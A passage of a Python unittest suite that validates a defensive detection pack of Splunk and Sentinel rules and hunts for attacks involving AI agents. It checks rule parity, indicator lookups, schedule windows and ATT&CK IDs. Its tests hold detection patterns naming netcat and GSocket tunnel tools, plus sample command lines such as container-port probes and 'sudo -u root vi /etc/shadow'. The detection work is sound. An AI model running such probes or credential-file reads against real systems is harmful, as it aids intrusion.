        # anchor, or two "ends with a dollar" tests on one line, may not reach the search as
        # written. One per line is the shape the older rules already use; where a literal dollar
        # is needed, build it (printf("%c", 36)) instead of typing it. Every .conf file, and every
        # search line however it is indented: four subsearch lines of R-D-AGT-012 start with two
        # spaces, and the Morpheus file was not read at all.
        for name in CONF_FILES:
            for line in read_asset(name).splitlines():
                if line.lstrip().startswith(("search =", "|", "[|")):
                    self.assertLess(line.count("$"), 2, f"{name}: {line[:80]}")

    def test_the_identity_chain_reads_the_writes_its_first_rule_reads(self):
        # REGRESSION: the chain lists the operations again, and the Sentinel copy lacked "Add owner
        # to service principal", so the chain missed a write its first rule sees. Since 2027-01-02
        # the Splunk chain reads the audit log as the Sentinel one does, so there are four lists.
        lists = {}
        for rule in ("R-B-AGT-008", "R-C-AGT-002"):
            for platform, text in self._identity_rule(rule).items():
                listed = re.search(r'\(\[?("Add service principal credentials".*?)\]?\)', text, re.S).group(1)
                lists[rule, platform] = set(re.findall(r'"([^"]+)"', listed))
        self.assertEqual(len(lists), 4)
        self.assertGreaterEqual(len(lists["R-B-AGT-008", "sentinel"]), 7)
        for key, listed in lists.items():
            self.assertEqual(listed, lists["R-B-AGT-008", "sentinel"], key)

    @staticmethod
    def _identity_rule(rule):
        """{platform: query} of an identity rule, comments left out on Sentinel."""
        spl = next(keys["search"] for _f, name, keys in splunk_searches() if name.startswith(rule + " "))
        return {"sentinel": dict(kql_units())[rule], "splunk": spl}

    def test_a_rule_that_appends_a_second_index_says_what_to_do_without_it(self):
        # REGRESSION: R-D-AGT-013 told a reader to "add the query-log half below if you collect MySQL
        # logs", when the search had that half in it already.
        seen = 0
        for file, name, keys in splunk_searches():
            if file != "splunk-savedsearches.conf":
                continue
            first, *appended = re.split(r"\| *append *\[", keys["search"])
            for clause in appended:
                index = re.match(r" *search index=(<[A-Z_]+>)", clause)
                if index and index.group(1) not in first:
                    seen += 1
                    self.assertRegex(keys["description"], r"The append clause reads .*?: delete it if you do not collect that log\.", name)
        self.assertEqual(seen, 1)

    def test_a_role_activation_raises_no_alert_of_its_own_and_still_ends_the_chain(self):
        # REGRESSION: "Add member to role" opens the name of every activation event of Privileged
        # Identity Management too. The Sentinel rule left those out and the Splunk one did not, so a
        # person turning on a role they hold was written at risk 70 on Splunk only. The Sentinel rule
        # left out more than that: every name with PIM in it, an assignment made through PIM
        # included. And the chain must go on seeing an activation, so on Splunk it may not read the
        # findings of a rule that leaves them out. The names are Microsoft's (Entra audit activity
        # reference, read 2027-01-02); no Splunk and no Sentinel ran either query.
        rule, chain = self._identity_rule("R-B-AGT-008"), self._identity_rule("R-C-AGT-002")
        self.assertIn('| where OperationName !has "PIM activation"\n', rule["sentinel"])
        self.assertIn('| where NOT like(op, "%(PIM activation)%") \\\n', rule["splunk"])
        for platform in ("sentinel", "splunk"):
            self.assertEqual(rule[platform].count("PIM"), 1, f"{platform}: a second test on the name")
            self.assertNotIn("PIM", chain[platform], platform)
        self.assertNotIn("R-B-AGT-008", chain["splunk"])
        self.assertIn("[search index=<AAD_INDEX> sourcetype=<AAD_AUDIT_SOURCETYPE> (", chain["splunk"])

    def test_the_actor_r_d_agt_024_looks_up_is_the_form_the_header_tells_a_reader_to_list(self):
        # REGRESSION: the header said "the account name in lower case, without domain", and event
        # 4769 writes dadmin@CONTOSO.LOCAL, so an account listed as told was never matched, nor was an
        # address, which both Kerberos events write as ::ffff:10.0.0.12. The two values are the ones in
        # Microsoft's examples (read 2027-01-02); neither platform ran the query.
        spl = next(keys["search"] for _f, name, keys in splunk_searches() if name.startswith("R-D-AGT-024 "))
        kql = dict(kql_units())["R-D-AGT-024"]
        address = re.search(r'address = replace\(IpAddress, "([^"]*)", ""\)', spl)
        self.assertIsNotNone(address, "the Splunk rule reads the address as Windows writes it")
        self.assertEqual(re.sub(address.group(1), "", "::ffff:10.0.0.12"), "10.0.0.12")
        self.assertIn('signal="user_enumeration", address, signal="kerberoast", mvindex(split(TargetUserName, "@"), 0), true(), SubjectUserName', spl)
        self.assertIn('| stats dc(item) AS distinct_items count values(address) AS src_ips', spl)
        self.assertIn("""ClientAddress = replace_string(extract(@'Name="IpAddress">([^<]*)<', 1, EventData), "::ffff:", "")""", kql)
        self.assertIn('Signal == "user enumeration", ClientAddress, Signal == "kerberoast", tostring(split(Requester, "@")[0]), SubjectUserName', kql)
        header = " ".join(read_asset("splunk-savedsearches.conf").replace("\n# ", " ").split())
        self.assertIn("the account name in lower case, without domain or realm (024, 027)", header)
        # Every rule that reads the list is in the header's account of it, and in the lookup's row.
        told = header[header.index("agt_sp_change_actors.csv is matched exactly."):]
        told = told[:told.index(" ------")]
        row = next(l for l in read_asset("lookups/README.md").splitlines() if l.startswith("| agt_sp_change_actors.csv |"))
        readers = {re.match(DETECTION_ID, name).group(0) for _f, name, keys in splunk_searches()
                   if "lookup agt_sp_change_actors.csv" in keys["search"]}
        self.assertGreater(len(readers), 5)
        for rule in readers:
            self.assertRegex(told, r"\([^)]*\b" + rule[-3:] + r"\b[^)]*\)", rule)
            self.assertIn(rule, row)

    def test_conf_stanza_names_are_unique_in_every_file(self):
        for name in CONF_FILES:
            stanzas = re.findall(r"^\[([^\]\n]+)\]$", read_asset(name), re.M)
            self.assertGreater(len(stanzas), 3, name)
            self.assertEqual(len(stanzas), len(set(stanzas)), name)

    def test_every_scheduled_search_has_a_time_range(self):
        # In the stanza, or typed into the search: the five baselines and R-P-AGT-010 do the second.
        for name in ("splunk-savedsearches.conf", "splunk-morpheus-native.conf"):
            for stanza, keys in conf_stanzas(read_asset(name)):
                has_range = keys.get("dispatch.earliest_time", "").strip() or re.search(r"\bearliest=-\d", keys.get("search", ""))
                self.assertTrue(has_range, f"{name} [{stanza}] searches all time")

    def test_splunk_hunts_use_only_the_placeholders_their_header_declares(self):
        header, body = self.splunk_hunts.split("\n[H-AGT-", 1)
        declared = set(re.findall(r"<[A-Z_]+>", header))
        used = set()
        for _name, keys in conf_stanzas("[H-AGT-" + body):
            used |= set(re.findall(r"<[A-Z_]+>", keys.get("search", "")))
        self.assertGreater(len(used), 3)
        self.assertEqual(used - declared, set())

    def test_a_splunk_hunt_carries_the_title_of_its_sentinel_hunt(self):
        # The number is pinned above; a stanza under the right number and another hunt's title
        # sends a reader comparing the two platforms to the wrong query.
        kql = dict(re.findall(r"^// --- (H-AGT-\d{3})\s+(.*?)[ -]*$", self.hunts, re.M))
        titles = re.findall(r"^\[(H-AGT-\d{3}) - (.*)\]$", self.splunk_hunts, re.M)
        self.assertGreater(len(titles), 10)
        for number, title in titles:
            self.assertTrue(kql[number].startswith(title), f"{number}: {title!r} is not how {kql[number]!r} opens")

    def test_a_hunt_that_judges_novelty_carries_its_range_in_the_search(self):
        # H-AGT-043 and H-AGT-044 call a caller or requester new if it is absent from the rest of
        # the result set, so the 30 days of history must be in the result set. A range set only by
        # dispatch.earliest_time is lost when the search is pasted into the search bar or run with
        # the time picker moved, and then everything seen in the last day is new. Where a hunt
        # writes earliest= in its search, it must agree with the stanza.
        # The novelty hunts of 2026-11-28 (H-AGT-048, 049, 053, 054, 057, 062) say the same in
        # their descriptions, and each such sentence is held to the search here.
        novelty = 0
        for name, keys in conf_stanzas(self.splunk_hunts):
            inline = re.findall(r"(?<![.\w])earliest=(\S+)", keys.get("search", ""))
            for value in inline:
                self.assertEqual(value, keys["dispatch.earliest_time"].strip(), name)
            if name.startswith(("H-AGT-043 ", "H-AGT-044 ")):
                self.assertEqual(inline, ["-30d@d"], name)
            if "written into the search" in keys.get("description", ""):
                novelty += 1
                self.assertTrue(inline, f"{name}: the description says the range is in the search, and it is not")
        self.assertGreaterEqual(novelty, 8)

    def test_every_technique_a_query_file_cites_is_live_in_attack_20_1(self):
        # splunk-hunting.conf cited T1562.001 and T1562.008, which ATT&CK v20 revoked (by T1685 and
        # T1685.002), while test_v20_renames_are_used read only the layer. Checked against the whole
        # catalogue, not a list of known-bad IDs: the rule files cite IDs the layer does not carry.
        catalogue = attack_catalogue()
        cited = 0
        for name in QUERY_FILES:
            for tid in sorted(set(re.findall(r"\bT\d{4}(?:\.\d{3})?\b", read_asset(name)))):
                cited += 1
                status = catalogue.get(tid, ("", set(), "not in ATT&CK"))[2]
                self.assertEqual(status, "live", f"{name} cites {tid}: {status}")
        self.assertGreater(cited, 50)

    def test_sentinel_queries_stay_inside_their_yaml_block(self):
        # No YAML parser in the standard library, so this checks the one thing that breaks the
        # file quietly: a query line that is not indented ends the block scalar early.
        blocks = re.findall(r"^query: \|\n(.*?)^entityMappings:", self.sentinel, re.S | re.M)
        self.assertEqual(len(blocks), len(re.findall(r"^id: ", self.sentinel, re.M)))
        for block in blocks:
            for line in block.splitlines():
                self.assertTrue(line == "" or line.startswith("  "), line[:80])

    def test_only_known_normalizing_parsers_are_called(self):
        # A misspelt parser is an unknown function, and the table test cannot see it.
        for text in (self.sentinel, self.hunts):
            for name in re.findall(r"\b_Im_\w+", text):
                self.assertIn(name, ("_Im_WebSession", "_Im_Authentication", "_Im_NetworkSession"))


def _sweep_held_back(action):
    """True for an indicator the IOC file says not to act on automatically. The sweep is a scheduled
    rule that raises alerts, so a row marked hunt, monitor or retro-hunt only, a baseline, a signup
    deny-list entry, or a legitimate service stays out of its lookup and is used from iocs.csv."""
    a = action.lower()
    return (a.startswith(("hunt", "monitor only", "retro-hunt only", "baseline", "deny self-service"))
            or "legitimate service" in a)


class IocSweepTests(unittest.TestCase):
    """R-D-AGT-012 matches published indicators against telemetry. Three things about it went wrong
    without any test noticing, and all three are properties of files, so they can be pinned:

    - the two lookup files are copies of iocs.csv rows and nothing held them to it;
    - the lookups carried rows the rule has no leg to match (application IDs), and five shared-egress
      addresses whose own action says retro-hunt only, beside four identical ones that were left out;
    - REGRESSION: the rule matched an indicator address only as a DESTINATION. About half of the
      published addresses are attacker sources (spray, sign-in, proxy and reconnaissance origins),
      which an egress match never sees, so a sign-in from a high-confidence address went unreported.
    """

    MATCHED_TYPES = {"domain", "ipv4", "user_agent", "sha256", "md5"}

    @classmethod
    def setUpClass(cls):
        with open(IOCS, newline="") as fh:
            cls.iocs = {r["value"].lower(): r for r in csv.DictReader(fh)}
        with open(ASSETS / "lookups" / "agt_iocs.csv", newline="") as fh:
            cls.lookup = list(csv.DictReader(fh))
        with open(ASSETS / "lookups" / "sentinel_watchlist.csv", newline="") as fh:
            cls.watchlist = list(csv.DictReader(fh))
        splunk = (ASSETS / "splunk-savedsearches.conf").read_text()
        sentinel = (ASSETS / "sentinel-rules.yaml").read_text()
        cls.splunk_rule = re.search(r"^\[R-D-AGT-012 .*?(?=^\[|\Z)", splunk, re.S | re.M).group(0)
        cls.sentinel_rule = re.search(r"^name: R-D-AGT-012 .*?(?=^---$|\Z)", sentinel, re.S | re.M).group(0)
        cls.hunts = (ASSETS / "hunting.kql").read_text()

    def test_the_two_lookups_carry_the_same_rows(self):
        self.assertEqual(list(self.lookup[0].keys()), ["ioc", "ioc_type", "confidence", "context", "source"])
        self.assertEqual(list(self.watchlist[0].keys()), ["Ioc", "IocType", "Confidence", "Context", "Source"])
        self.assertEqual([list(r.values()) for r in self.lookup], [list(r.values()) for r in self.watchlist])

    def test_every_lookup_row_is_an_ioc_row_with_the_same_facts(self):
        self.assertGreater(len(self.lookup), 100)
        for r in self.lookup:
            src = self.iocs.get(r["ioc"].lower())
            self.assertIsNotNone(src, f"{r['ioc']} is in the sweep lookup but not in iocs.csv")
            # Context too: 154.64.252.77 gained a clause in iocs.csv and kept the old one in both
            # lookups, which the alert then shows an analyst.
            self.assertEqual((r["ioc_type"], r["confidence"], r["source"], r["context"]),
                             (src["type"], src["confidence"], src["source"], src["context"]), r["ioc"])

    def test_the_lookup_is_exactly_the_rows_the_rule_may_alert_on(self):
        want = {v for v, r in self.iocs.items()
                if r["type"] in self.MATCHED_TYPES and not _sweep_held_back(r["action"])}
        have = {r["ioc"].lower() for r in self.lookup}
        self.assertEqual(have - want, set(), "in the sweep lookup, but not matchable or marked hands-off in iocs.csv")
        self.assertEqual(want - have, set(), "an alertable indicator in iocs.csv is missing from the sweep lookup")

    def test_the_rule_has_a_leg_for_every_type_in_the_lookup(self):
        for ioc_type in sorted({r["ioc_type"] for r in self.lookup}):
            self.assertIn(ioc_type, self.MATCHED_TYPES)
            self.assertIn(f'"{ioc_type}"', self.splunk_rule, f"no Splunk leg reads {ioc_type} rows")

    def test_addresses_are_matched_as_a_source_as_well_as_a_destination(self):
        # REGRESSION. Splunk: one leg per data model that carries an inbound source address.
        for field in ("All_Traffic.dest", "All_Traffic.src", "Web.src", "Authentication.src"):
            self.assertRegex(self.splunk_rule, r"rename ioc AS " + re.escape(field) + r"\b", field)
        # Sentinel: the three Entra sign-in tables and the source address of a web session.
        for table in ("SigninLogs", "AADNonInteractiveUserSignInLogs", "AADServicePrincipalSignInLogs"):
            self.assertRegex(self.sentinel_rule, r"\(" + table + r"\n", table)
        self.assertEqual(len(re.findall(r"Ioc = IPAddress", self.sentinel_rule)), 3)
        self.assertIn("pack_array(HttpUserAgent, SrcIpAddr)", self.sentinel_rule)

    def test_low_confidence_rows_are_not_matched_inbound_or_raised_as_high(self):
        # A shared VPN or CDN egress address matched as a SOURCE fires on ordinary visitors.
        inbound = [l for l in self.splunk_rule.splitlines()
                   if re.search(r"rename ioc AS (All_Traffic\.src|Web\.src|Authentication\.src)", l)]
        self.assertEqual(len(inbound), 3)
        for leg in inbound:
            self.assertIn('confidence!="low"', leg)
        self.assertIn('| where Confidence != "low";', self.sentinel_rule)

    def test_the_hunt_for_application_ids_watches_every_published_one(self):
        apps = {v for v, r in self.iocs.items() if r["type"] == "entra_app_id"}
        self.assertGreater(len(apps), 3)
        block = re.search(r"^// --- H-AGT-016 .*?^let watched = dynamic\(\[(.*?)\]\);", self.hunts, re.S | re.M)
        self.assertIsNotNone(block)
        self.assertEqual(set(re.findall(r'"([0-9a-f-]{36})"', block.group(1))), apps)


class LookupFileTests(unittest.TestCase):
    """The lookup files the searches read: Splunk's inputlookup errors on one that is missing."""

    def test_every_lookup_a_search_reads_ships_or_is_written_by_a_search(self):
        text = "\n".join(path.read_text() for path in sorted(ASSETS.glob("*.conf")))
        read = set(re.findall(r"\| *(?:lookup|inputlookup)(?: +\w+=\w+)* +(\w+\.csv)", text))
        written = set(re.findall(r"\| *outputlookup(?: +\w+=\w+)* +(\w+\.csv)", text))
        shipped = {path.name for path in (ASSETS / "lookups").glob("*.csv")}
        self.assertGreater(len(read), 9)
        self.assertEqual(read - shipped - written, set())

    def test_the_validator_requires_every_lookup_file(self):
        # REGRESSION: its list named six, and its comment said the seeds were all there. The four it
        # left out could be deleted with every suite green.
        text = (ROOT / "scripts" / "validate-skill-pack.ps1").read_text()
        required = set(re.findall(r'^ +"examples/agentic-ai-attacks/lookups/([^"]+)",?$', text, re.M))
        self.assertEqual(required, {path.name for path in (ASSETS / "lookups").glob("*.csv")})


class SavedSearchScheduleTests(unittest.TestCase):
    """REGRESSION. A rule that judges single events and reads a window longer than its schedule
    writes an event in the overlap to the risk index twice. Nine of the first rules did; the rules
    added later were fixed and these were not. A rule may still read further back than it runs when
    it has to, and then it is named here with the reason, so the overlap is a decision on the page
    rather than an accident in a stanza."""

    # Rules that count or pair events ACROSS a window and so must look back further than they run.
    # Each reports again while its condition holds; a consumer that sums risk should count one
    # finding per rule and entity per window, as the chain rules do (first occurrence per host).
    SLIDING = {
        "R-B-AGT-002": "regular cadence needs 12 gaps in 24 hours",
        "R-D-AGT-003": "spray: 10 principals in an hour",
        "R-B-AGT-004": "first contact, judged against an hour and a baseline",
        "R-B-AGT-005": "novel child process, judged against an hour and a baseline",
        "R-B-AGT-008": "a day's writes against a 30-day envelope",
        "R-P-AGT-010": "a line fitted over 14 daily points, once a day",
        "R-C-AGT-001": "chain: steps up to 26 hours apart",
        "R-C-AGT-002": "chain: steps up to 5 hours apart",
        "R-D-AGT-017": "pair: a specification fetch, then routes within two minutes",
        "R-D-AGT-018": "pair: a canary login, then an admin attempt within a minute",
        "R-D-AGT-019": "three accounts from one source inside the window",
        "R-D-AGT-020": "three service principals, or a failure then a success, in an hour",
        "R-D-AGT-028": "credential guessing at volume in an hour",
        "R-C-AGT-003-M": "pair: a new TLS client, then regular calls within the hour",
    }

    @staticmethod
    def _minutes(value):
        m = re.fullmatch(r"-(\d+)([mhd])@[mhd]", value)
        if m:
            return int(m.group(1)) * {"m": 1, "h": 60, "d": 1440}[m.group(2)]
        if re.fullmatch(r"@[mhd]|now", value):
            return 0
        raise AssertionError(f"unreadable time modifier {value!r}")

    def _rules(self):
        # The Morpheus variants too: R-B-AGT-005-M ran every 10 minutes and read 15, the same
        # double write, in the one file this test did not open.
        text = read_asset("splunk-savedsearches.conf") + "\n" + read_asset("splunk-morpheus-native.conf")
        for stanza in re.split(r"\n(?=\[)", text):
            head = re.match(r"\[(R-[A-Z]-AGT-\d{3}(?:-M)?) ", stanza)
            if not head:
                continue  # a baseline builder
            # A rule with no time range in its stanza bounds itself in the first line of its search.
            # Until 2027-01-02 it was passed over here, so R-P-AGT-010, which reads 14 days every day,
            # stood in no list.
            earliest = re.search(r"^dispatch\.earliest_time\s*=\s*(\S+)", stanza, re.M) or \
                re.search(r"^search = .*?(?<![.\w])earliest=(\S+)", stanza, re.M)
            latest = (re.search(r"^dispatch\.latest_time\s*=\s*(\S+)", stanza, re.M) or
                      re.search(r"^search = .*?(?<![.\w])latest=(\S+)", stanza, re.M)).group(1)
            minute, hour = re.search(r"^cron_schedule\s*=\s*(\S+) (\S+) ", stanza, re.M).groups()
            if minute.startswith("*/"):
                period = int(minute[2:])
            elif hour == "*":
                period = 60 // len(minute.split(","))
            else:
                period = 1440
            window = self._minutes(earliest.group(1)) - self._minutes(latest)
            yield head.group(1), window, period, stanza, earliest.group(1)

    def test_a_rule_reads_one_schedule_period_unless_it_is_named_as_sliding(self):
        seen = 0
        for rule, window, period, _stanza, _earliest in self._rules():
            seen += 1
            if rule in self.SLIDING:
                continue
            self.assertEqual(window, period, f"{rule} reads {window} minutes every {period}: an event in the overlap is written twice")
        self.assertGreater(seen, 25)

    def test_every_rule_named_as_sliding_still_overlaps(self):
        found = {rule: (window, period) for rule, window, period, _s, _e in self._rules()}
        for rule in self.SLIDING:
            self.assertIn(rule, found)
            window, period = found[rule]
            self.assertGreater(window, period, f"{rule} no longer overlaps; take it off the list")

    def test_the_header_names_every_rule_that_overlaps(self):
        # REGRESSION: the header tells a reader which rules to count once per window, and R-P-AGT-010,
        # which writes the same client every day for as long as its line holds, was not among them.
        text = read_asset("splunk-savedsearches.conf")
        header = " ".join(text[:text.index("\n[")].replace("\n# ", " ").split())
        listed = re.search(r"reports again while its condition holds: (.*?) and the two chains\.", header).group(1)
        named, prefix = {"R-C-AGT-001", "R-C-AGT-002"}, None
        for family, number in re.findall(r"(R-[A-Z]-AGT-)?(\d{3})", listed):
            prefix = family or prefix
            named.add(prefix + number)
        self.assertEqual(named, {rule for rule in self.SLIDING if not rule.endswith("-M")})

    # A bound inside a search that is meant to differ from its stanza, and why.
    OWN_WINDOW = {
        ("R-C-AGT-003-M", "-4h@h"): "the calls are read two hours further back, so that a host that was already calling is not reported",
    }

    def test_a_time_bound_inside_a_search_agrees_with_its_stanza(self):
        # An earliest= typed in the search string overrides dispatch.earliest_time, so a stanza
        # edited alone changes nothing. Every bound is compared, a subsearch's too. Until 2027-01-02
        # only those in minutes on the first line were, and R-C-AGT-002's subsearch read -6h under a
        # stanza of -6h@h.
        seen = set()
        for rule, _window, _period, stanza, earliest in self._rules():
            search = re.search(r"^search = (.*)", stanza, re.M | re.S).group(1)
            search = "\n".join(l for l in search.splitlines() if not l.startswith("#"))
            for inline in re.findall(r"(?<![.\w])earliest=([^\s\]]+)", search):
                if (rule, inline) in self.OWN_WINDOW:
                    seen.add((rule, inline))
                    continue
                self.assertEqual(inline, earliest, f"{rule}: earliest={inline} in the search, {earliest} in the stanza")
        self.assertEqual(seen, set(self.OWN_WINDOW), "a window listed here as the search's own is gone")



class TwinHuntTests(unittest.TestCase):
    """splunk-hunting.conf is the Splunk side of hunting.kql from H-AGT-032 on, and its header says
    every list, pattern and threshold is the KQL hunt's. Only the hunt numbers were compared, while
    eleven searches were rewritten by script; a dropped process name or a changed threshold would
    have passed. Lists are read where both platforms write them literally; thresholds in every
    hunt of the pair."""

    @classmethod
    def setUpClass(cls):
        cls.kql = {uid: body for uid, body in kql_units() if uid.startswith("H-")}
        cls.spl = {re.match(DETECTION_ID, name).group(0): keys["search"]
                   for fname, name, keys in splunk_searches() if fname == "splunk-hunting.conf"}

    @staticmethod
    def _in_list(text, field):
        """Values of `field in~ (...)` (KQL) or `field IN (...)` (SPL), lower-cased."""
        out = set()
        for m in re.finditer(r"(?<![\w.])" + re.escape(field) + r"\s+(?:in~?|IN)\s*\(([^)]*)\)", text):
            out |= {v.lower() for v in re.findall(r'"([^"\\]*)"', m.group(1))}
        return out

    def test_the_process_lists_of_h_agt_036_are_the_same(self):
        k, s = self.kql["H-AGT-036"], self.spl["H-AGT-036"]
        kql_parents = self._in_list(k, "InitiatingProcessFileName") | {
            v.lower() + "*" for v in re.findall(r'InitiatingProcessFileName startswith "([^"]+)"', k)}
        spl_parents = self._in_list(s, "Processes.parent_process_name") | {
            v.lower() for v in re.findall(r'Processes\.parent_process_name="([^"]+\*)"', s)}
        self.assertGreater(len(kql_parents), 8)
        self.assertEqual(spl_parents, kql_parents)
        kql_children = self._in_list(k, "FileName")
        self.assertGreater(len(kql_children), 15)
        self.assertEqual(self._in_list(s, "Processes.process_name"), kql_children)

    def test_the_scanner_and_tracer_lists_of_h_agt_038_are_the_same(self):
        k, s = self.kql["H-AGT-038"], self.spl["H-AGT-038"]
        kql_scanners = set(re.findall(r'iff\(ProcessCommandLine contains "(\w+)", 1, 0\)', k))
        self.assertGreater(len(kql_scanners), 5)
        self.assertEqual(set(re.findall(r'if\(like\(cmd, "%(\w+)%"\), 1, 0\)', s)), kql_scanners)
        kql_names = set(re.findall(r'FileName =~ "(\w+)"', k))
        spl_names = set(re.findall(r'(?<![\w.])process_name="(\w+)"', s))
        for m in re.finditer(r"in\(process_name, ([^)]*)\)", s):
            spl_names |= set(re.findall(r'"(\w+)"', m.group(1)))
        self.assertGreater(len(kql_names), 3)
        self.assertEqual(spl_names, kql_names)

    def test_the_file_types_of_h_agt_040_are_the_same(self):
        k, s = self.kql["H-AGT-040"], self.spl["H-AGT-040"]
        kql_ext = set(re.search(r'\\\.\(([a-z|]+)\)\$', k).group(1).split("|"))
        self.assertGreater(len(kql_ext), 5)
        self.assertEqual(set(re.findall(r'TargetFilename="\*\.(\w+)"', s)), kql_ext)
        self.assertIn('"web.config"', k)
        self.assertIn('"web.config"', s)

    def test_the_event_names_of_h_agt_042_are_the_same(self):
        k, s = self.kql["H-AGT-042"], self.spl["H-AGT-042"]
        names = set(re.findall(r'"([A-Z][A-Za-z]+)"', k))
        self.assertGreater(len(names), 12)
        self.assertEqual(set(re.findall(r'"([A-Z][A-Za-z]+)"', s)), names)

    # A comparison written on one platform only, for a platform reason.
    THRESHOLD_ONE_SIDE = {
        "H-AGT-034": ("splunk", {("<", "3")},
                      "Splunk names the signal with if(distinct_errors < 3, ...) where KQL writes iff(DistinctErrors >= 3, ...)"),
        "H-AGT-037": ("kql", {(">", "0")},
                      "KQL drops a command naming no kind with array_length(...) > 0; Splunk with isnotnull(kind)"),
        "H-AGT-041": ("kql", {("<=", "60")},
                      "KQL pairs the two operations within 60 minutes with datetime_diff; Splunk with streamstats time_window=1h, asserted below"),
    }

    @staticmethod
    def _thresholds(text):
        text = re.sub(r'@?"(?:[^"\\]|\\.)*"', '""', text)
        return set(re.findall(r"(>=|<=|>|<)\s*(\d+(?:\.\d+)?)\b(?!\s*[dhms]\b)", text))

    def test_every_threshold_is_the_same_on_both_platforms(self):
        self.assertGreater(len(self.spl), 10)
        for uid in sorted(self.spl):
            spl, kql = self._thresholds(self.spl[uid]), self._thresholds(self.kql[uid])
            side, extra, _why = self.THRESHOLD_ONE_SIDE.get(uid, ("", set(), ""))
            if side == "splunk":
                self.assertEqual(spl - kql, extra, f"{uid}: the platform difference listed here is gone or has changed")
                spl -= extra
            elif side == "kql":
                self.assertEqual(kql - spl, extra, f"{uid}: the platform difference listed here is gone or has changed")
                kql -= extra
            self.assertEqual(spl, kql, uid)
        self.assertIn("time_window=1h", self.spl["H-AGT-041"])

    def test_the_tunnel_lists_of_h_agt_030_and_r_d_agt_025_are_the_same(self):
        # The two are one detection: H-AGT-030 is the Sentinel hunt, R-D-AGT-025 the Splunk-only
        # rule. GSocket's names (gs-dbus, gs-db, defunct, a gsocket command line) were added to the
        # hunt and not to the rule (second retrospective, P2H-01), and nothing compared them.
        k = self.kql["H-AGT-030"]
        s = next(keys["search"] for fname, name, keys in splunk_searches()
                 if fname == "splunk-savedsearches.conf" and name.startswith("R-D-AGT-025 "))
        names = self._in_list(k, "FileName")
        self.assertGreater(len(names), 15)
        self.assertEqual(self._in_list(s, "Processes.process_name"), names)
        kql_cmd = {v.lower() for v in re.findall(r'ProcessCommandLine contains "([^"]+)"', k)}
        self.assertGreater(len(kql_cmd), 4)
        self.assertEqual({v.lower() for v in re.findall(r'Processes\.process="\*([^"*]+)\*"', s)}, kql_cmd)

    def test_the_port_check_of_h_agt_039_is_the_same_and_reads_the_wiz_form(self):
        # P2H-02: the arm keyed on nc, ncat and netcat, while a Linux sensor reports the resolved
        # image (nc.openbsd, busybox). The proposed fix's single regex needed two separate spaces
        # before -z and so missed `nc -vz`, the form the hunt is for; these strings pin that.
        k, s = self.kql["H-AGT-039"], self.spl["H-AGT-039"]
        kql_lists = {frozenset(v.lower() for v in re.findall(r'"([^"]+)"', m))
                     for m in re.findall(r"FileName in~ \(([^)]*)\)", k)}
        spl_lists = {frozenset(v.lower() for v in re.findall(r'"([^"]+)"', m))
                     for m in re.findall(r"in\(pname, ([^)]*)\)", s)}
        self.assertEqual(len(kql_lists), 2)
        self.assertEqual(spl_lists, kql_lists)
        port_names = next(l for l in kql_lists if "nc" in l)
        self.assertLessEqual(port_names | {"nsenter", "capsh"}, self._in_list(s, "Processes.process_name"))
        arm = re.search(r'FileName in~ \([^)]*"nc"[^)]*\)(.*?), "port check', k, re.S).group(1)
        rxs = re.findall(r'matches regex @"([^"]+)"', arm)
        self.assertEqual(len(rxs), 3)
        for cmd in ("nc -vz -w1 192.0.2.10 2375", "/usr/bin/nc.openbsd -vz 192.0.2.10 10250", "busybox nc -vz host 2379"):
            self.assertTrue(all(re.search(rx, cmd) for rx in rxs), cmd)
        for cmd in ("rsync -az src 192.0.2.10 2375", "nc -v 192.0.2.10 2375", "nc -vz 192.0.2.10 22"):
            self.assertFalse(all(re.search(rx, cmd) for rx in rxs), cmd)

    def test_the_compiler_arm_of_h_agt_056_is_the_same_and_reads_resolved_names(self):
        # Third retrospective, P3B-03: the arm matched gcc, cc, g++ and ld by exact name, while on
        # Debian and Ubuntu those are links (readlink -f on Ubuntu 24.04: x86_64-linux-gnu-gcc-13,
        # x86_64-linux-gnu-g++-13, x86_64-linux-gnu-ld.bfd) and a sensor names the resolved image,
        # the premise of H-AGT-039 above. Splunk's tstats cannot take a regex, so its base search
        # lists wildcards, and every name the regex accepts must pass those wildcards too.
        # P3B-08: the sudo test missed an option with its own argument (sudo -u root vi).
        import fnmatch
        k, s = self.kql["H-AGT-056"], self.spl["H-AGT-056"]
        kql_rx = re.search(r'FileName =~ "make" or FileName matches regex @"([^"]+)", "compiler or linker"', k).group(1)
        spl_rx = re.search(r'pname="make" OR match\(pname, "([^"]+)"\), "compiler or linker"', s).group(1)
        self.assertEqual(spl_rx, kql_rx)
        base = self._in_list(s, "Processes.process_name")
        resolved = ("gcc", "cc", "g++", "c++", "clang", "ld", "ld.bfd", "gcc-13", "clang-18",
                    "x86_64-linux-gnu-gcc-13", "x86_64-linux-gnu-g++-13", "x86_64-linux-gnu-ld.bfd",
                    "aarch64-linux-gnu-gcc", "x86_64-pc-linux-gnu-gcc")
        for name in resolved:
            self.assertRegex(name, kql_rx)
            self.assertTrue(any(fnmatch.fnmatchcase(name, w) for w in base), f"{name}: no Splunk base-search value admits it")
        for name in ("gcc-ar-13", "x86_64-linux-gnu-objdump", "ldconfig", "ldd", "ccache", "clangd", "make"):
            self.assertNotRegex(name, kql_rx)
        self.assertIn("make", base)
        py = lambda rx: rx.replace("\\z", "\\Z")
        k_sudo = py(re.search(r'FileName =~ "sudo" and ProcessCommandLine matches regex @"([^"]+)"', k).group(1))
        s_sudo = py(re.search(r'pname="sudo" AND match\(process, "([^"]+)"\)', s).group(1))
        self.assertEqual(s_sudo, k_sudo)
        for cmd in ("sudo vi", "/usr/bin/sudo -n vim x", "sudo -u root vi /etc/shadow", "sudo -E -u root /usr/bin/vim f"):
            self.assertRegex(cmd, k_sudo)
        for cmd in ("sudo visudo", "sudo vimdiff a b", "sudo ls vi", "sudo -l"):
            self.assertNotRegex(cmd, k_sudo)

    def test_the_terms_of_h_agt_064_are_the_same(self):
        # Microsoft's six relay, coercion and AD CS terms (2026-12-01), has_any in KQL and a
        # wildcard each in Splunk.
        k, s = self.kql["H-AGT-064"], self.spl["H-AGT-064"]
        terms = {v.lower() for v in re.findall(r'"([^"]+)"', re.search(r"has_any \(([^)]*)\)", k).group(1))}
        self.assertEqual(len(terms), 6)
        self.assertEqual({v.lower() for v in re.findall(r'Processes\.process="\*([^"*]+)\*"', s)}, terms)

    def test_the_writers_of_h_agt_065_are_the_same_and_an_empty_hash_pools_nothing(self):
        k, s = self.kql["H-AGT-065"], self.spl["H-AGT-065"]
        kql_writers = self._in_list(k, "InitiatingProcessFileName") | {
